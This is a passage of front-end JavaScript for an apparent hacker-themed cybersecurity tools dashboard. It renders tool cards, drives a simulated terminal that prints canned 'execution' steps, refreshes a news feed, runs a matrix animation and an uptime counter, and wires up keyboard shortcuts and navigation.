            addTerminalLine('Tip: Click the tool card in the UI to visit its official website', 'output');
        }
    } else if (lower === 'news') {
        fetchCyberNews();
        addTerminalLine('News feed refreshed from Reddit (r/cybersecurity, r/netsec)');
    } else if (lower === 'matrix') {
        const canvas = document.querySelector('.matrix-canvas');
        canvas.style.opacity = canvas.style.opacity === '0.15' ? '0.4' : '0.15';
        addTerminalLine('Matrix intensity toggled');
    } else if (lower === 'clear') {
        body.innerHTML = '';
        addTerminalLine('Terminal cleared');
    } else if (lower === 'exit') {
        closeTerminal();
    } else {
        addTerminalLine(`Command not found: ${cmd}`, 'error');
    }
}

function executeToolSimulation(toolName) {
    const body = document.getElementById('terminalBody');
    const tool = findTool(toolName);

    if (!tool) {
        addTerminalLine(`Tool not found: ${toolName}`, 'error');
        return;
    }

    addTerminalLine(`[EXECUTING] ${tool.name}...`, 'exec');
    addTerminalLine(`> ${tool.description}`, 'output');

    const steps = [
        '[*] Initializing module...',
        '[*] Loading signatures...',
        '[*] Scanning targets...',
        '[*] Analyzing results...',
        '[+] Execution complete'
    ];

    let stepIndex = 0;
    const interval = setInterval(() => {
        addTerminalLine(steps[stepIndex], 'output');
        stepIndex++;
        if (stepIndex >= steps.length) clearInterval(interval);
    }, 400);
}

// ============================================
// TOOL RENDERING
// ============================================

function renderTools(category) {
    const gridId = `${category}Tools`;
    const grid = document.getElementById(gridId);
    if (!grid) {
        console.error('Grid not found:', gridId);
        return;
    }
    grid.innerHTML = '';

    const tools = toolsData[category];
    if (!tools || tools.length === 0) {
        grid.innerHTML = '<div style="color:#666; padding:20px;">No tools in this category</div>';
        return;
    }

    tools.forEach(tool => {
        const card = document.createElement('div');
        card.className = 'tool-card';
        card.dataset.tool = tool.name;
        card.dataset.website = tool.website || '';
        card.innerHTML = `
            <div class="tool-header">
                <h3>${tool.name}</h3>
                <button class="exec-btn" data-tool="${tool.name}">EXEC</button>
            </div>
            <p>${tool.description}</p>
            <span class="category">${tool.category.trim()}</span>
        `;
        grid.appendChild(card);
    });

    grid.querySelectorAll('.exec-btn').forEach(btn => {
        btn.addEventListener('click', (e) => {
            e.stopPropagation();
            openTerminal();
            processCommand(`exec ${btn.dataset.tool}`);
        });
    });

    grid.querySelectorAll('.tool-card').forEach(card => {
        card.addEventListener('click', (e) => {
            if (e.target.classList.contains('exec-btn')) return;
            const toolName = card.dataset.tool;
            const website = card.dataset.website;

            if (toolDocs[toolName]) {
                openToolModal(toolName);
            } else if (website) {
                window.open(website, '_blank');
            }
        });
    });
}

function renderDashboard() {
    const grid = document.getElementById('dashboardTools');
    if (!grid) {
        console.error('Dashboard tools grid not found');
        return;
    }
    grid.innerHTML = '';

    const allTools = [];
    Object.values(toolsData).forEach(arr => allTools.push(...arr));
    const featured = allTools.slice(0, 6);

    featured.forEach(tool => {
        const card = document.createElement('div');
        card.className = 'tool-card';
        card.dataset.tool = tool.name;
        card.dataset.website = tool.website || '';
        card.innerHTML = `
            <div class="tool-header">
                <h3>${tool.name}</h3>
                <button class="exec-btn" data-tool="${tool.name}">EXEC</button>
            </div>
            <p>${tool.description}</p>
            <span class="category">${tool.category.trim()}</span>
        `;
        grid.appendChild(card);
    });

    grid.querySelectorAll('.exec-btn').forEach(btn => {
        btn.addEventListener('click', (e) => {
            e.stopPropagation();
            openTerminal();
            processCommand(`exec ${btn.dataset.tool}`);
        });
    });

    grid.querySelectorAll('.tool-card').forEach(card => {
        card.addEventListener('click', (e) => {
            if (e.target.classList.contains('exec-btn')) return;
            const toolName = card.dataset.tool;
            const website = card.dataset.website;

            if (toolDocs[toolName]) {
                openToolModal(toolName);
            } else if (website) {
                window.open(website, '_blank');
            }
        });
    });
}

function updateStats() {
    const totalTools = Object.values(toolsData).reduce((sum, arr) => sum + arr.length, 0);
    const totalCategories = Object.keys(toolsData).length;
    const toolsEl = document.getElementById('totalTools');
    const catsEl = document.getElementById('totalCategories');
    const execsEl = document.getElementById('totalExecutions');
    if (toolsEl) toolsEl.textContent = totalTools;
    if (catsEl) catsEl.textContent = totalCategories;
    if (execsEl) execsEl.textContent = '0';
    console.log('Stats updated:', totalTools, 'tools,', totalCategories, 'categories');
}

// ============================================
// UPTIME COUNTER
// ============================================

function startUptime() {
    const start = Date.now();
    setInterval(() => {
        const diff = Date.now() - start;
        const h = Math.floor(diff / 3600000).toString().padStart(2, '0');
        const m = Math.floor((diff % 3600000) / 60000).toString().padStart(2, '0');
        const s = Math.floor((diff % 60000) / 1000).toString().padStart(2, '0');
        document.getElementById('uptime').textContent = `${h}:${m}:${s}`;
    }, 1000);
}

// Global error handler
window.addEventListener('error', (e) => {
    console.error('Global JS error:', e.error);
});

// ============================================
// KEYBOARD SHORTCUTS
// ============================================


document.addEventListener('keydown', (e) => {
    if ((e.key === '`' || (e.ctrlKey && e.key === 'k')) && !e.shiftKey) {
        e.preventDefault();
        if (terminalOverlay.classList.contains('active')) {
            closeTerminal();
        } else {
            openTerminal();
        }
    }

    if (e.key === 'Escape' && toolModal.classList.contains('active')) {
        closeToolModal();
    }

    const input = document.getElementById('terminalInput');
    if (terminalOverlay.classList.contains('active') && document.activeElement === input) {
        if (e.key === 'Enter') {
            const cmd = input.value;
            addTerminalLine(`root@cyber:~$ ${cmd}`, 'command');
            processCommand(cmd);
            input.value = '';
            terminalHistoryIndex = -1;
        } else if (e.key === 'ArrowUp') {
            e.preventDefault();
            terminalHistoryIndex = Math.min(terminalHistoryIndex + 1, terminalHistory.length - 1);
            if (terminalHistoryIndex >= 0) input.value = terminalHistory[terminalHistoryIndex];
        } else if (e.key === 'ArrowDown') {
            e.preventDefault();
            terminalHistoryIndex = Math.max(terminalHistoryIndex - 1, -1);
            input.value = terminalHistoryIndex >= 0 ? terminalHistory[terminalHistoryIndex] : '';
        }
    }
});

// ============================================
// NAVIGATION
// ============================================

document.addEventListener('DOMContentLoaded', () => {
    try {
        updateStats();
        renderDashboard();

        const navLinks = document.querySelectorAll('.nav-link');
        navLinks.forEach(link => {
            link.addEventListener('click', (e) => {
                e.preventDefault();
                navLinks.forEach(l => l.classList.remove('active'));
                link.classList.add('active');

                const section = link.dataset.section;
                document.querySelectorAll('section').forEach(s => s.classList.remove('active'));
                document.getElementById(section).classList.add('active');

                if (section !== 'dashboard') {
                    renderTools(section);
                }
            });
        });

        document.querySelector('.nav-link.active').click();

        fetchCyberNews().catch(err => console.error('News fetch failed (non-critical):', err));
        initMatrixRain();
        startUptime();

        document.getElementById('closeTerminal').addEventListener('click', closeTerminal);
        document.getElementById('closeToolModal').addEventListener('click', closeToolModal);
        document.getElementById('refreshBtn').addEventListener('click', fetchCyberNews);

        // Install tab switching
        document.querySelectorAll('.install-tab').forEach(tab => {
            tab.addEventListener('click', () => {
                document.querySelectorAll('.install-tab').forEach(t => t.classList.remove('active'));
                document.querySelectorAll('.install-pane').forEach(p => p.classList.remove('active'));
                tab.classList.add('active');
                document.getElementById('install-' + tab.dataset.os).classList.add('active');
            });
        });

        // Click overlay to close modal
        toolModal.addEventListener('click', (e) => {
            if (e.target === toolModal) closeToolModal();
        });
    } catch (err) {
        console.error('App initialization error:', err);
        // Fallback: set stats directly
        const toolsEl = document.getElementById('totalTools');
        const catsEl = document.getElementById('totalCategories');
        if (toolsEl) toolsEl.textContent = '20';
        if (catsEl) catsEl.textContent = '4';
    }
});